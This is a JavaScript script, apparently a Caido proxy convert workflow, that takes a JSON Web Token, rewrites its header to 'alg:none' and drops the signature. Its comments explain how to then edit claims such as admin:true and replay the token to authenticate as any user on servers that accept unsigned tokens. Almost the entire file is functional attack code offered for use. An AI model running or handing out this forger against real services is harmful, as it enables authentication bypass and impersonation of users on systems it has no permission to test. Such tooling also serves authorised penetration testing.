/**
 * ============================================================================
 *  CONVERT WORKFLOW — JWT "alg:none" Forger
 * ============================================================================
 *  WHAT IT DOES
 *    Takes a JWT (paste/select the token as input) and produces a forged token
 *    with the signature stripped and the header algorithm set to "none". If the
 *    target accepts unsigned tokens (a classic JWT flaw), you can then edit the
 *    payload (e.g. {"admin":true}) and authenticate as anyone.
 *
 *    This only TRANSFORMS the token — you still edit the payload and test it.
 *
 *  HOW TO USE
 *    Convert workflow: Convert Start -> Javascript(this) -> Convert End.
 *    Select a JWT in Replay/History -> Convert -> JWT alg:none Forger.
 *    Then decode the payload with the built-in "JWT Decode" node, edit claims,
 *    re-encode, and replay.
 *
 *  @param {BytesInput} input
 *  @param {SDK} sdk
 *  @returns {string}  the forged token (header.payload. with empty signature)
 * ============================================================================
 */
export function run(input, sdk) {
  const token = sdk.asString(input).trim();

  // base64url helpers (QuickJS has atob/btoa in Caido's environment; fall back if not).
  const b64urlEncode = (str) => {
    let b64;
    try { b64 = btoa(str); }
    catch (e) {
      // minimal manual base64 fallback
      const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
      let out = "", i = 0;
      while (i < str.length) {
        const c1 = str.charCodeAt(i++), c2 = str.charCodeAt(i++), c3 = str.charCodeAt(i++);
        const e1 = c1 >> 2, e2 = ((c1 & 3) << 4) | (c2 >> 4);
        const e3 = isNaN(c2) ? 64 : ((c2 & 15) << 2) | (c3 >> 6), e4 = isNaN(c3) ? 64 : c3 & 63;
        out += chars[e1] + chars[e2] + (e3 === 64 ? "=" : chars[e3]) + (e4 === 64 ? "=" : chars[e4]);
      }
      b64 = out;
    }
    return b64.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  };
  const b64urlDecode = (seg) => {
    let s = seg.replace(/-/g, "+").replace(/_/g, "/");
    while (s.length % 4) s += "=";
    try { return atob(s); } catch (e) { return seg; }
  };

  const parts = token.split(".");
  if (parts.length < 2) {
    sdk.console.warn("JWT alg:none: input does not look like a JWT (need header.payload[.sig]).");
    return token;
  }

  // Decode header, force alg:none, keep other header fields.
  let header = {};
  try { header = JSON.parse(b64urlDecode(parts[0])); } catch (e) { header = { typ: "JWT" }; }
  header.alg = "none";

  const newHeader = b64urlEncode(JSON.stringify(header));
  const payload = parts[1]; // leave payload as-is; edit it after decoding

  // alg:none token: header.payload.  (empty signature; note the trailing dot)
  const forged = `${newHeader}.${payload}.`;
  sdk.console.log("JWT alg:none forged. Now decode & edit the payload claims, then replay.");
  return forged;
}
